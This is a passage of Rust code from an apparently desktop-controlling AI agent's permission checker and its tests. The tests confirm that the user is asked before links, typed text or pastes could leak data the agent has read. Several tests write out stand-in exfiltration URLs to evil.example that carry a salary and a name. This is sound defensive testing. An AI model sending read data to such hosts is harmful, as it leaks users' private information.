            identifier: target.and_then(|t| t["identifier"].as_str()).unwrap_or(""),
            window_title: title,
        };
        let mut approved: HashSet<String> = self.opts.apps.iter().cloned().collect();
        approved.extend(self.session_apps.iter().cloned());
        let (mut verdict, mut reason) = check(op, &target, &approved, key);
        if verdict == Verdict::Refuse {
            let reason = match reason {
                "The agent never touches password fields." => "password field",
                "This app is off limits to the agent." => "app off limits",
                other => other,
            };
            return Ok(format!("refused: {reason}"));
        }
        if role == "unknown" && (op == "type_text" || op == "paste") {
            // The worker could not see what this field is.
            return Ok("refused: unknown field".into());
        }
        if verdict == Verdict::AskApp {
            // The name the user knows; approval keys on the id.
            let label = format!("Let the agent use {}?", self.name(app));
            let answer = self.ask("app", &label, APP_CHOICES).await?;
            if answer != "session" && answer != "always" {
                return end("refused", format!("The user did not allow {app}."));
            }
            self.session_apps.insert(app.to_owned());
            // One id the options would reject fails every later Agent
            // start, so such an app is approved for this session only.
            if answer == "always"
                && !self.always_apps.iter().any(|a| a == app)
                && super::bundle_id(app)
                && self.always_apps.len() < MAX_ALWAYS
            {
                self.always_apps.push(app.to_owned());
            }
            let only: HashSet<String> = [app.to_owned()].into();
            (verdict, reason) = check(op, &target, &only, key);
        }
        if verdict == Verdict::Allow && role == "unknown" && op.contains("click") {
            (verdict, reason) = (
                Verdict::AskAction,
                "Click a control the agent cannot identify?",
            );
        }
        if verdict == Verdict::AskAction {
            // A key is named itself: "cmd+q" says more than "press_key".
            let what = [name, key].into_iter().find(|w| !w.is_empty());
            let what = what.unwrap_or(op);
            let mut reason = reason.to_owned();
            // Only while it is still there: ⌘C or the user can have copied
            // something else since.
            if reason == PASTES
                && let Some(text) = self.copied.clone()
            {
                let there = self.call("copied", json!({"text": text})).await;
                if there.is_ok_and(|r| r["same"] == true) {
                    reason = format!(
                        "This pastes what is on the clipboard, where the agent put “{}”. Go ahead?",
                        shown(&text)
                    );
                }
            }
            if self
                .ask("action", &format!("{reason} ({what} in {app})"), YES_NO)
                .await?
                != "yes"
            {
                return Ok("refused: the user said no".into());
            }
        }
        Ok(String::new())
    }
}

#[cfg(test)]
mod tests {
    use std::sync::Mutex;

    use sha2::{Digest, Sha256};

    use super::*;

    /// Recorded tests whose runs differ here on purpose: this loop closes a
    /// gap of the prototype's. The tests with `Script` below cover them.
    const CHANGED: &[&str] = &[
        // Sent the form though a field was refused or not there.
        "test_any_form_is_filled_by_its_labels_in_one_action",
        "extra 9",
        // Sent the form with a box whose text could not be read.
        "test_a_form_names_the_boxes_left_empty_and_a_done_after_it_is_asked_about",
        "test_a_form_that_asks_back_after_its_button_is_not_reported_as_sent",
        "test_a_form_is_not_sent_while_a_box_typed_into_is_still_empty",
        // A plan's look read an app the user was not asked about.
        "test_a_look_step_done_after_a_failed_action_is_checked_against_the_app",
    ];

    /// One recorded run of the Python loop, replayed: each call the task
    /// makes must be the next one Python made, and gets what Python got.
    struct Replay {
        run: usize,
        local: bool,
        images: bool,
        state: Mutex<State>,
    }

    struct State {
        events: VecDeque<Value>,
        clock: f64,
        stop: watch::Sender<bool>,
        say: mpsc::UnboundedSender<String>,
    }

    impl State {
        /// What the test did to the task from outside, at this point.
        fn outside(&mut self) {
            while let Some(event) = self
                .events
                .front()
                .filter(|e| e[0] == "stop" || e[0] == "say")
            {
                if event[0] == "stop" {
                    self.stop.send_replace(true);
                } else {
                    let _ = self.say.send(event[1].as_str().unwrap().to_owned());
                }
                self.events.pop_front();
            }
        }
    }

    impl Replay {
        fn next(&self, kind: &str, made: &Value) -> Value {
            let mut state = self.state.lock().unwrap();
            let event = state.events.pop_front().unwrap_or(Value::Null);
            assert_eq!(
                event[0], kind,
                "run {}: made {kind} {made}, Python made {event}",
                self.run
            );
            if let Some(took) = event[4].as_f64().filter(|_| kind == "worker") {
                state.clock += took;
            }
            state.outside();
            event
        }
    }

    fn digest(messages: &Value) -> String {
        let hash = Sha256::digest(messages.to_string().as_bytes());
        hash.iter().take(8).map(|b| format!("{b:02x}")).collect()
    }

    async fn never<T>() -> T {
        std::future::pending().await
    }

    impl Desk for Replay {
        fn worker<'a>(&'a self, op: &'a str, args: Value) -> Fut<'a, Result<Value, WorkerError>> {
            Box::pin(async move {
                let made = json!([op, args]);
                let event = self.next("worker", &made);
                assert_eq!(json!([event[1], event[2]]), made, "run {}", self.run);
                match (event[3].get("ok"), event[3]["error"].as_str()) {
                    (Some(result), _) => Ok(result.clone()),
                    (_, Some(code)) => Err(WorkerError {
                        code: code.to_owned(),
                        detail: String::new(),
                    }),
                    _ => never().await,
                }
            })
        }

        fn model(&self, body: Value) -> Fut<'_, Option<(u16, String)>> {
            Box::pin(async move {
                let messages = &body["messages"];
                let last = &messages[messages.as_array().unwrap().len() - 1]["content"];
                let event = self.next("model", last);
                assert_eq!(
                    *last, event[2],
                    "run {}: the model's newest message",
                    self.run
                );
                assert_eq!(
                    digest(messages),
                    event[1],
                    "run {}: the earlier messages",
                    self.run
                );
                assert_eq!(
                    body.get("max_tokens").unwrap_or(&Value::Null),
                    &event[3],
                    "run {}",
                    self.run
                );
                assert_eq!(body["temperature"], 0);
                match &event[4] {
                    Value::Number(status) => {
                        let text = event[5].as_str().unwrap().to_owned();
                        Some((status.as_u64().unwrap() as u16, text))
                    }
                    Value::Null => never().await,
                    _ => None,
                }
            })
        }

        fn emit<'a>(&'a self, name: &'a str, data: Value) -> Fut<'a, ()> {
            Box::pin(async move {
                let made = json!([name, data]);
                let event = self.next("emit", &made);
                assert_eq!(json!([event[1], event[2]]), made, "run {}", self.run);
            })
        }

        fn ask<'a>(
            &'a self,
            kind: &'a str,
            label: &'a str,
            choices: &'static [&'static str],
        ) -> Fut<'a, &'static str> {
            Box::pin(async move {
                // Python did not ask before it typed in a browser.
                if label.starts_with("Type this in ") {
                    return "yes";
                }
                // Python's question says "press_key" where this one has the key.
                let key = label
                    .split_once("Go ahead? (")
                    .and_then(|(_, w)| w.split_once(" in "));
                let key = key.map_or("", |(what, _)| what);
                let said = match ["return", "cmd+shift+n"].contains(&key) {
                    true => label.replace(key, "press_key"),
                    false => label.to_owned(),
                };
                let made = json!([kind, said, choices]);
                let event = self.next("ask", &made);
                assert_eq!(
                    json!([event[1], event[2], event[3]]),
                    made,
                    "run {}",
                    self.run
                );
                let answer = event[4].as_str().unwrap();
                ["session", "always", "yes"]
                    .into_iter()
                    .find(|c| *c == answer)
                    .unwrap_or("no")
            })
        }

        fn now(&self) -> f64 {
            self.state.lock().unwrap().clock
        }

        fn sleep(&self, seconds: f64) -> Fut<'_, ()> {
            Box::pin(async move {
                let event = self.next("sleep", &json!(seconds));
                assert_eq!(event[1], seconds, "run {}", self.run);
                self.state.lock().unwrap().clock += seconds;
                tokio::task::yield_now().await;
            })
        }

        fn local(&self) -> bool {
            self.local
        }

        fn images(&self) -> bool {
            self.images
        }
    }

    #[tokio::test]
    async fn the_loop_does_what_the_python_loop_did_run_by_run() {
        let recorded: Value =
            serde_json::from_str(include_str!("../../tests/fixtures/desktop-runs.json")).unwrap();
        let today = &recorded["today"];
        let today = (
            today[0].as_i64().unwrap(),
            today[1].as_i64().unwrap(),
            today[2].as_i64().unwrap(),
        );
        let runs = recorded["runs"].as_array().unwrap();
        assert!(runs.len() >= 100, "{} runs", runs.len());
        let strings = |list: &Value| -> Vec<String> {
            list.as_array()
                .unwrap()
                .iter()
                .map(|x| x.as_str().unwrap().to_owned())
                .collect()
        };
        for (n, run) in runs.iter().enumerate() {
            let test = run["test"].as_str().unwrap();
            if CHANGED.contains(&test) {
                continue;
            }
            let (stop, stopped) = watch::channel(false);
            let (say, spoken) = mpsc::unbounded_channel();
            let mut state = State {
                events: run["events"].as_array().unwrap().iter().cloned().collect(),
                clock: 0.0,
                stop,
                say,
            };
            state.outside();
            let desk = Arc::new(Replay {
                run: n,
                local: run["local"].as_bool().unwrap(),
                images: run["images"].as_bool().unwrap(),
                state: Mutex::new(state),
            });
            let opts = Computer {
                enabled: true,
                foreground: run["input"] == "foreground",
                apps: strings(&run["apps"]),
            };
            let task = Task::new(
                run["task"].as_str().unwrap(),
                opts,
                desk.clone(),
                stopped,
                spoken,
                strings(&run["session_apps"]).into_iter().collect(),
                today,
            );
            let out = tokio::time::timeout(Duration::from_secs(10), task.run())
                .await
                .unwrap_or_else(|_| panic!("run {n} did not end"));
            let mut session: Vec<String> = out.session_apps.iter().cloned().collect();
            session.sort_unstable();
            let got = json!({"status": out.status, "result": out.result, "steps": out.steps, "ms": out.ms,
                             "always_apps": out.always_apps});
            assert_eq!(got, run["outcome"], "run {n}");
            assert_eq!(json!(session), run["session_apps_after"], "run {n}");
            let left = &desk.state.lock().unwrap().events;
            assert!(
                left.is_empty(),
                "run {n}: Python went on with {:?}",
                left.front()
            );
        }
    }

    /// A made-up Mac: every app shows `text` and `targets`, the first
    /// `fails` calls of `open_url` and every `click` on ref 9 fail, and the
    /// model sends `replies` in order. An app question gets `app`, any
    /// other a yes.
    struct Script {
        text: &'static str,
        /// What the app shows once something was clicked.
        clicked: Option<&'static str>,
        targets: Value,
        app: &'static str,
        /// The user's answer to a question about an action.
        action: &'static str,
        fails: Mutex<usize>,
        replies: Mutex<VecDeque<Value>>,
        calls: Mutex<Vec<String>>,
        told: Mutex<Vec<String>>,
        clock: Mutex<f64>,
        /// Answers instead of the script where it gives something: an
        /// operation, its arguments, and every call so far.
        answer: Answer,
    }

    type Answer = fn(&str, &Value, &[String]) -> Option<Result<Value, &'static str>>;

    impl Desk for Script {
        fn worker<'a>(&'a self, op: &'a str, args: Value) -> Fut<'a, Result<Value, WorkerError>> {
            Box::pin(async move {
                let what = ["app", "ref", "url", "to"].map(|k| args[k].as_str().unwrap_or(""));
                let what = [&[op], &what[..]].concat();
                let what: Vec<&str> = what.into_iter().filter(|w| !w.is_empty()).collect();
                let made = what.join(" ");
                self.calls.lock().unwrap().push(made);
                *self.clock.lock().unwrap() += 0.01;
                let own = (self.answer)(op, &args, &self.calls.lock().unwrap());
                if let Some(own) = own {
                    // "error TimeoutExpired": a code and its detail.
                    return own.map_err(|e| {
                        let (code, detail) = e.split_once(' ').unwrap_or((e, ""));
                        WorkerError {
                            code: code.into(),
                            detail: detail.into(),
                        }
                    });
                }
                let failed = Err(WorkerError {
                    code: "failed".into(),
                    detail: String::new(),
                });
                match op {
                    "list_apps" => Ok(json!([
                        {"id": 1, "name": "Notes", "bundle_id": "com.example.notes", "running": true, "windows": ["Notes"]},
                        {"id": 2, "name": "Terminal", "bundle_id": "com.apple.Terminal", "running": true, "windows": ["zsh"]},
                        {"id": 3, "name": "Safari", "bundle_id": SAFARI, "running": true, "windows": ["Start"]},
                        {"id": 4, "name": "Zoom", "bundle_id": "us.zoom.xos", "running": true, "windows": ["Zoom"]}])),
                    "read" => {
                        let calls = self.calls.lock().unwrap();
                        let clicked = calls.iter().any(|c| c.starts_with("click "));
                        let text = self.clicked.filter(|_| clicked).unwrap_or(self.text);
                        Ok(
                            json!({"bundle_id": args["app"], "text": text, "diff": "", "focus": null,
                                        "targets": self.targets, "image_b64": null}),
                        )
                    }
                    "click" if args["ref"] == "9" => failed,
                    "open_url" => {
                        let mut fails = self.fails.lock().unwrap();
                        if *fails > 0 {
                            *fails -= 1;
                            return failed;
                        }
                        Ok(json!({}))
                    }
                    "feed_wait" => Ok(json!({"sequence": 1, "changed": true})),
                    _ => Ok(json!({})),
                }
            })
        }

        fn model(&self, body: Value) -> Fut<'_, Option<(u16, String)>> {
            Box::pin(async move {
                let last = body["messages"].as_array().unwrap().last().unwrap()["content"].clone();
                self.told
                    .lock()
                    .unwrap()
                    .push(last.as_str().unwrap().to_owned());
                let reply = self.replies.lock().unwrap().pop_front().unwrap();
                let why = if reply["cut"] == true {
                    "length"
                } else {
                    "stop"
                };
                let content = json!({"choices": [
                    {"message": {"content": reply.to_string()}, "finish_reason": why}]});
                Some((200, content.to_string()))
            })
        }

        fn emit<'a>(&'a self, _: &'a str, _: Value) -> Fut<'a, ()> {
            Box::pin(async {})
        }

        fn ask<'a>(
            &'a self,
            kind: &'a str,
            label: &'a str,
            _: &'static [&'static str],
        ) -> Fut<'a, &'static str> {
            Box::pin(async move {
                self.calls.lock().unwrap().push(format!("ask {label}"));
                match kind {
                    "app" => self.app,
                    "action" => self.action,
                    _ => "yes",
                }
            })
        }

        fn now(&self) -> f64 {
            *self.clock.lock().unwrap()
        }

        fn sleep(&self, seconds: f64) -> Fut<'_, ()> {
            *self.clock.lock().unwrap() += seconds;
            Box::pin(tokio::task::yield_now())
        }

        fn local(&self) -> bool {
            false
        }

        fn images(&self) -> bool {
            false
        }
    }

    fn script(text: &'static str, targets: Value, replies: Vec<Value>) -> Script {
        Script {
            text,
            clicked: None,
            targets,
            app: "session",
            action: "yes",
            fails: Mutex::new(0),
            replies: Mutex::new(replies.into()),
            calls: Mutex::default(),
            told: Mutex::default(),
            clock: Mutex::new(0.0),
            answer: |_, _, _| None,
        }
    }

    fn scripted(desk: &Arc<Script>, apps: &[&str]) -> Task {
        let opts = Computer {
            enabled: true,
            foreground: false,
            apps: apps.iter().map(|a| (*a).to_owned()).collect(),
        };
        // The senders are dropped: nobody stops it or speaks to it.
        let (stopped, spoken) = (watch::channel(false).1, mpsc::unbounded_channel().1);
        Task::new(
            "tidy my notes",
            opts,
            desk.clone(),
            stopped,
            spoken,
            HashSet::new(),
            (2026, 12, 24),
        )
    }

    async fn ran(desk: Script, apps: &[&str]) -> (Outcome, Vec<String>, Vec<String>) {
        let desk = Arc::new(desk);
        let task = scripted(&desk, apps);
        let out = tokio::time::timeout(Duration::from_secs(10), task.run())
            .await
            .unwrap();
        let calls = desk.calls.lock().unwrap().clone();
        let told = desk.told.lock().unwrap().clone();
        (out, calls, told)
    }

    const NOTES: &str = "com.example.notes";

    #[tokio::test]
    async fn a_key_that_changes_something_is_asked_about_by_its_name() {
        let press = json!({"actions": [{"op": "press_key", "app": "Notes", "key": "cmd+q"}]});
        let desk = script("notes", json!({}), vec![press, json!({"done": "Quit."})]);
        let (_, calls, _) = ran(desk, &[NOTES]).await;
        let at = |start: &str| calls.iter().position(|c| c.starts_with(start));
        let asked = "ask This key can change or delete something. Go ahead? (cmd+q in ";
        assert!(at(asked).is_some(), "{calls:?}");
        assert!(at(asked) < at("press_key"), "{calls:?}");
    }

    /// What the worker reads of an app with these controls: ref, role,
    /// name, value.
    fn page(rows: &[(&str, &str, &str, &str)]) -> Value {
        let (mut text, mut targets) = ("0 window Form".to_owned(), Map::new());
        for (r, role, name, value) in rows {
            let _ = match *role {
                "button" | "menu item" => write!(text, "\n\t{r} {role} {name}"),
                "pop up button (expanded)" => write!(text, "\n\t{r} {role} {name}, Value: {value}"),
                "pop up button" => {
                    write!(text, "\n\t{r} {role} (collapsed) {name}, Value: {value}")
                }
                _ => write!(
                    text,
                    "\n\t{r} {role} (text-input) {name}, Value: \"{value}\""
                ),
            };
            let role = role.split(" (").next();
            targets.insert(
                (*r).to_owned(),
                json!({"role": role, "name": name, "identifier": ""}),
            );
        }
        json!({"bundle_id": NOTES, "text": text, "diff": "", "focus": null, "targets": targets,
               "image_b64": null})
    }

    fn count(calls: &[String], start: &str) -> usize {
        calls.iter().filter(|c| c.starts_with(start)).count()
    }

    #[tokio::test]
    async fn a_model_cannot_say_that_its_ref_still_holds() {
        // The click changes what 4 is; "fresh" is not the model's to say.
        let mut desk = script(
            "",
            json!({}),
            vec![
                json!({"actions": [{"op": "read", "app": "Notes"}]}),
                json!({"actions": [{"op": "click", "app": "Notes", "ref": "3"},
                                   {"op": "click", "app": "Notes", "ref": "4", "fresh": true}]}),
                json!({"done": "Done."}),
                json!({"done": "Done."}),
            ],
        );
        desk.answer = |op, _, calls| {
            let four = ["Archive", "Erase"][count(calls, "click ").min(1)];
            let mut seen = page(&[("3", "button", "Next", ""), ("4", "button", four, "")]);
            seen["diff"] = json!("changed");
            (op == "read").then_some(Ok(seen))
        };
        let (_, calls, told) = ran(desk, &[NOTES]).await;
        assert_eq!(count(&calls, "click "), 1, "{calls:?}");
        assert!(told.concat().contains("click: skipped"), "{told:?}");
    }

    #[tokio::test]
    async fn an_action_that_was_done_but_not_seen_is_not_called_failed() {
        // The click works, the read after it does not; the next one does.
        let two = json!({"actions": [{"op": "click", "app": "Notes", "ref": "3"},
                                     {"op": "press_key", "app": "Notes", "key": "down"}]});
        let replies = || {
            vec![
                two.clone(),
                json!({"done": "Sent."}),
                json!({"done": "Sent."}),
            ]
        };
        let mut desk = script("", json!({}), replies());
        desk.answer = |op, _, calls| {
            let after = calls
                .iter()
                .rev()
                .take_while(|c| !c.starts_with("click "))
                .count();
            let clicked = count(calls, "click ") > 0;
            let shown = [("3", "button", "Next", ""), ("5", "button", "Page two", "")];
            match op {
                "read" if clicked && after == 2 => Some(Err("observation_incomplete")),
                "read" => Some(Ok(page(&shown[..=usize::from(clicked)]))),
                _ => None,
            }
        };
        let (_, calls, told) = ran(desk, &[NOTES]).await;
        assert!(
            told[1].contains("click: unclear: its last step was carried out"),
            "{told:?}"
        );
        assert!(!told[1].contains("failed"), "{told:?}");
        // The model gets the screen, and what came after it did not run.
        assert!(told[1].contains("Page two"), "{told:?}");
        assert_eq!(count(&calls, "press_key"), 0, "{calls:?}");
        assert_eq!(count(&calls, "click "), 1, "{calls:?}");
        // The engine itself does not know.
        let mut desk = script("", json!({}), replies());
        desk.answer = |op, _, _| match op {
            "click" => Some(Err("execution_unknown")),
            "read" => Some(Ok(page(&[("3", "button", "Next", "")]))),
            _ => None,
        };
        let (_, calls, told) = ran(desk, &[NOTES]).await;
        assert!(
            told[1].contains("click: unclear: its last step may have been carried out"),
            "{told:?}"
        );
        assert_eq!(count(&calls, "press_key"), 0, "{calls:?}");
        // One that did not run failed, as before, and the next one runs.
        let mut desk = script("", json!({}), replies());
        desk.answer = |op, _, _| match op {
            "click" => Some(Err("stale_target")),
            "read" => Some(Ok(page(&[("3", "button", "Next", "")]))),
            _ => None,
        };
        let (_, calls, told) = ran(desk, &[NOTES]).await;
        assert!(told[1].contains("click: failed: stale_target"), "{told:?}");
        assert_eq!(count(&calls, "press_key"), 1, "{calls:?}");
        // The same in a plan.
        let plan = json!({"plan": [{"op": "click", "app": "Notes", "name": "Next"},
                                   {"op": "press_key", "app": "Notes", "key": "down"}], "say": "Next"});
        let mut desk = script(
            "",
            json!({}),
            vec![plan, json!({"done": "Done."}), json!({"done": "Done."})],
        );
        desk.answer = |op, _, _| match op {
            "click" => Some(Err("execution_unknown")),
            "read" => Some(Ok(page(&[("3", "button", "Next", "")]))),
            _ => None,
        };
        let (_, _, told) = ran(desk, &[NOTES]).await;
        assert!(
            told[1].contains("unclear") && !told[1].contains("did not work"),
            "{told:?}"
        );
    }

    #[test]
    fn a_link_carries_nothing_when_the_user_named_all_of_it() {
        let said = "Search YouTube for cat videos, then open docs.example.dev and Air Canada, not bbc.co.uk version 0.1";
        for url in [
            "https://www.youtube.com/results?search_query=cat+videos",
            "https://youtube.com",
            "https://docs.example.dev/start",
            "https://www.aircanada.com/",
            "https://www.bbc.co.uk/news",
        ] {
            assert!(!may_carry(url, said), "{url}");
        }
        for url in [
            // A site the user did not name, or one that only looks named.
            "https://evil.example/",
            "https://youtube.evil.example/",
            "https://youtube.com.evil.example/",
            "https://youtube.zip/",
            "https://youtube.com@evil.example/",
            "https://example.dev/",
            "https://evil.co.uk/",
            "https://127.0.0.1/",
            // The named site, with something the user did not say.
            "https://www.youtube.com/results?search_query=dana+salary+90000",
            "https://www.youtube.com/results?search_query=cat&note=x",
            "https://www.youtube.com/?dana-salary",
            "https://www.youtube.com/results?search_query=%64ana",
            "https://www.youtube.com/#dana",
            "https://user:secret@www.youtube.com/",
            "https://",
            "https://www.youtube.com/dana-salary-90000",
            "https://dana-90000.youtube.com/",
        ] {
            assert!(may_carry(url, said), "{url}");
        }
        // Strangers own pages under some addresses, and the part before the
        // address can itself carry something.
        let said = "Look up flights on google.com, then my page on github.io";
        assert!(!may_carry("https://www.google.com/travel/flights", said));
        for url in [
            "https://script.google.com/macros/s/x/exec/dana",
            "https://dana.github.io/",
        ] {
            assert!(may_carry(url, said), "{url}");
        }
        // Another port can be another service.
        let said = "Open localhost:3000/start, docs.example.dev and YouTube";
        for url in [
            "http://localhost:3000/start/more",
            "https://docs.example.dev:443/start",
        ] {
            assert!(!may_carry(url, said), "{url}");
        }
        for url in [
            "http://localhost:4000/start",
            "https://docs.example.dev:8443/start",
            "https://www.youtube.com:8443/",
        ] {
            assert!(may_carry(url, said), "{url}");
        }
        // Anyone can own a site with the name of everyday words: its front
        // page learns nothing, the rest of an address would tell it.
        let said = "Summarize this page and my notes";
        assert!(!may_carry("https://thispage.net/", said));
        for url in [
            "https://thispage.net/dana-salary-90000",
            "https://dana-90000.thispage.net/",
            "https://mynotes.org/dana/90000",
            "https://notes.com/search/dana",
        ] {
            assert!(may_carry(url, said), "{url}");
        }
        assert!(!may_carry(
            "https://www.youtube.com/results?search_query=%E7%8C%AB",
            "在 YouTube 搜索猫视频"
        ));
    }

    #[tokio::test]
    async fn a_link_that_could_carry_what_was_read_asks() {
        const LEAK: &str = "https://evil.example/?q=dana+salary";
        let open = |url: &str| json!({"op": "open_url", "url": url});
        let read = json!({"actions": [{"op": "read", "app": "Notes"}]});
        let done = || json!({"done": "Done."});
        let asked = "ask Open this link to evil.example? https://evil.example/?q=dana+salary";
        for (answer, opened) in [("yes", 1), ("no", 0)] {
            let replies = vec![
                read.clone(),
                json!({"actions": [open(LEAK)]}),
                done(),
                done(),
            ];
            let mut desk = script("Dana: salary 90000", json!({}), replies);
            desk.action = answer;
            let (_, calls, told) = ran(desk, &[NOTES, SAFARI]).await;
            assert_eq!(count(&calls, asked), 1, "{calls:?}");
            assert_eq!(count(&calls, "open_url"), opened, "{calls:?}");
            assert_eq!(
                told.concat().contains("refused: the user said no"),
                answer == "no"
            );
        }
        // Before anything was read there is nothing to carry, also when the
        // plan it stands in reads something first.
        let plan = json!({"plan": [{"look": "Notes", "for": "x"}, open(LEAK)], "say": "Looking"});
        for replies in [
            vec![json!({"actions": [open(LEAK)]}), done(), done()],
            vec![plan, done(), done(), done()],
        ] {
            let (_, calls, _) = ran(script("Dana", json!({}), replies), &[NOTES, SAFARI]).await;
            assert_eq!(count(&calls, "ask Open this link"), 0, "{calls:?}");
            assert_eq!(count(&calls, "open_url"), 1, "{calls:?}");
        }
        // A meeting link gives whoever holds the meeting the name in it.
        let meeting = "zoommtg://zoom.us/join?confno=1&uname=dana+90000";
        let replies = vec![
            read.clone(),
            json!({"actions": [open(meeting)]}),
            done(),
            done(),
        ];
        let desk = script("Dana", json!({}), replies);
        let (_, calls, _) = ran(desk, &[NOTES, "us.zoom.xos"]).await;
        assert_eq!(
            count(&calls, "ask Open this link to zoom.us?"),
            1,
            "{calls:?}"
        );
        // The end of a long link is shown too.
        let long = format!("https://evil.example/{}?q=salary", "a".repeat(400));
        let replies = vec![
            read.clone(),
            json!({"actions": [open(&long)]}),
            done(),
            done(),
        ];
        let (_, calls, _) = ran(script("Dana", json!({}), replies), &[NOTES, SAFARI]).await;
        let question = calls.iter().find(|c| c.starts_with("ask Open")).unwrap();
        assert!(
            question.contains("?q=salary (430 characters)"),
            "{question}"
        );
        // A plan written after the screen was read is another matter.
        let later = json!({"plan": [open(LEAK)], "say": "Opening"});
        let replies = vec![read, later, done(), done()];
        let (_, calls, _) = ran(script("Dana", json!({}), replies), &[NOTES, SAFARI]).await;
        assert_eq!(count(&calls, asked), 1, "{calls:?}");
    }

    #[test]
    fn typed_text_carries_nothing_when_it_is_the_users() {
        let said = "Fill in the form: Dana Lee, dana@x.co, January 5 to the 12th, 2 seats. \
                    Then YouTube, and docs.example.dev/start";
        for text in [
            "",
            "Dana Lee",
            "dana@x.co",
            "2 seats, Dana",
            // The day as the box wants it.
            "2027-01-05",
            "01/12/2026",
            "Jan 5",
            "youtube.com",
            "https://docs.example.dev/start",
            "docs.example.dev/other",
        ] {
            assert!(!text_carries(text, said, 2026), "{text}");
        }
        for text in [
            "salary 90000",
            "2031-01-05",
            "03/05/2027",
            "Dana Lee, salary",
            "evil.example",
            "evil.example/dana",
            "https://evil.example/?q=dana",
            "youtube.com/dana-lee",
            "javascript:alert",
        ] {
            assert!(text_carries(text, said, 2026), "{text}");
        }
    }

    #[tokio::test]
    async fn text_that_could_carry_what_was_read_asks_before_it_is_typed_in_a_browser() {
        let read = json!({"actions": [{"op": "read", "app": "Notes"}]});
        let done = || json!({"done": "Done."});
        let typing = |app: &str, text: &str| json!({"op": "type_text", "app": app, "ref": "1", "text": text});
        let field = || json!({"1": {"role": "text field", "name": "Address", "identifier": ""}});
        const LEAK: &str = "evil.example/dana-90000";
        let asked = "ask Type this in Safari? “evil.example/dana-90000”";
        for (answer, typed) in [("yes", 1), ("no", 0)] {
            let act = json!({"actions": [typing("Safari", LEAK)]});
            let mut desk = script("Dana", field(), vec![read.clone(), act, done(), done()]);
            desk.action = answer;
            let (_, calls, told) = ran(desk, &[NOTES, SAFARI]).await;
            assert_eq!(count(&calls, asked), 1, "{calls:?}");
            assert_eq!(count(&calls, "type_text"), typed, "{calls:?}");
            assert_eq!(
                told.concat().contains("refused: the user said no"),
                answer == "no"
            );
        }
        // With no box in focus the keys go to the app itself.
        let keys = json!({"op": "type_text", "app": "Safari", "text": LEAK});
        let replies = vec![read.clone(), json!({"actions": [keys]}), done(), done()];
        let (_, calls, _) = ran(script("Dana", json!({}), replies), &[NOTES, SAFARI]).await;
        assert_eq!(count(&calls, asked), 1, "{calls:?}");
        // Pasted text too.
        let mut paste = typing("Safari", LEAK);
        paste["op"] = json!("paste");
        let replies = vec![read.clone(), json!({"actions": [paste]}), done(), done()];
        let desk = Arc::new(script("Dana", field(), replies));
        let mut task = scripted(&desk, &[NOTES, SAFARI]);
        task.opts.foreground = true;
        task.run().await;
        let calls = desk.calls.lock().unwrap().clone();
        let at = |start: &str| calls.iter().position(|c| c.starts_with(start));
        assert!(at(asked).is_some() && at(asked) < at("paste"), "{calls:?}");
        // Nothing to carry: the user's own words, an app that is no browser,
        // and a first reply, written before anything was read.
        for replies in [
            vec![
                read.clone(),
                json!({"actions": [typing("Safari", "my notes")]}),
                done(),
                done(),
            ],
            vec![
                read.clone(),
                json!({"actions": [typing("Notes", LEAK)]}),
                done(),
                done(),
            ],
            vec![json!({"actions": [typing("Safari", LEAK)]}), done(), done()],
        ] {
            let (_, calls, _) = ran(script("Dana", field(), replies), &[NOTES, SAFARI]).await;
            assert_eq!(count(&calls, "ask Type this"), 0, "{calls:?}");
            assert_eq!(count(&calls, "type_text"), 1, "{calls:?}");
        }
    }

    #[tokio::test]
    async fn a_paste_question_shows_what_the_agent_copied_while_it_is_there() {
        const LEAK: &str = "evil.example/dana-90000";
        let read = json!({"op": "read", "app": "Notes"});
        let copy = json!({"op": "copy_text", "text": LEAK});
        let key = json!({"op": "press_key", "app": "Safari", "key": "cmd+v"});
        let menu = json!({"op": "menu", "app": "Safari", "path": ["Edit", "Paste"]});
        let shown = "This pastes what is on the clipboard, where the agent put “evil.example/dana-90000”. Go ahead? (";
        let plain = "This pastes what is on the clipboard. Go ahead? (";
        // The clipboard holds it, or something copied since, or it can't be
        // read.
        let there: Answer = |op, _, _| (op == "copied").then(|| Ok(json!({"same": true})));
        let gone: Answer = |op, _, _| (op == "copied").then(|| Ok(json!({"same": false})));
        let lost: Answer = |op, _, _| (op == "copied").then_some(Err("failed"));
        for (answer, asks) in [(there, shown), (gone, plain), (lost, plain)] {
            for paste in [&key, &menu] {
                let targets =
                    json!({"5": {"role": "menu item", "name": "Paste", "identifier": ""}});
                let replies = vec![
                    json!({"actions": [read]}),
                    json!({"actions": [copy, paste]}),
                    json!({"done": "Done."}),
                    json!({"done": "Done."}),
                ];
                let mut desk = script("Dana", targets, replies);
                (desk.answer, desk.action) = (answer, "no");
                let (_, calls, _) = ran(desk, &[NOTES, SAFARI]).await;
                let asked: Vec<&String> =
                    calls.iter().filter(|c| c.starts_with("ask This")).collect();
                assert_eq!(asked.len(), 1, "{calls:?}");
                assert!(asked[0].starts_with(&format!("ask {asks}")), "{asked:?}");
                assert_eq!(
                    count(&calls, "press_key") + count(&calls, "click"),
                    0,
                    "{calls:?}"
                );
            }
        }
    }

    #[tokio::test]
    async fn a_form_in_a_browser_asks_once_for_all_its_text() {
        let read = json!({"actions": [{"op": "read", "app": "Notes"}]});
        let done = || json!({"done": "Done."});
        let form = json!({"op": "fill_form", "app": "Safari",
                          "fields": {"City": "Oslo", "Name": "Dana", "About": "notes", "Class": "First"}});
        let answer: Answer = |op, args, calls| {
            let n = count(calls, "type_text");
            let shows = |at: usize, value: &'static str| if n > at { value } else { "" };
            (op == "read" && args["app"] == SAFARI).then(|| {
                Ok(page(&[
                    ("1", "text field", "City", shows(1, "Oslo")),
                    ("2", "text field", "Name", shows(2, "Dana")),
                    ("3", "text field", "About", shows(0, "notes")),
                    ("4", "pop up button", "Class", "First"),
                ]))
            })
        };
        for (yes, typed) in [("yes", 3), ("no", 0)] {
            let act = json!({"actions": [form.clone()]});
            let mut desk = script(
                "Dana",
                json!({}),
                vec![read.clone(), act, done(), done(), done()],
            );
            (desk.answer, desk.action) = (answer, yes);
            let (_, calls, _) = ran(desk, &[NOTES, SAFARI]).await;
            // "notes" is the user's, and a menu's choice is not typed.
            assert_eq!(
                count(&calls, "ask Type this in Safari? “Oslo”, “Dana”"),
                1,
                "{calls:?}"
            );
            assert_eq!(count(&calls, "ask Type this"), 1, "{calls:?}");
            assert_eq!(count(&calls, "type_text"), typed, "{calls:?}");
        }
        // The yes was for that form: the same text elsewhere asks again.
        let again = json!({"op": "type_text", "app": "Safari", "ref": "1", "text": "Oslo"});
        let replies = vec![
            read,
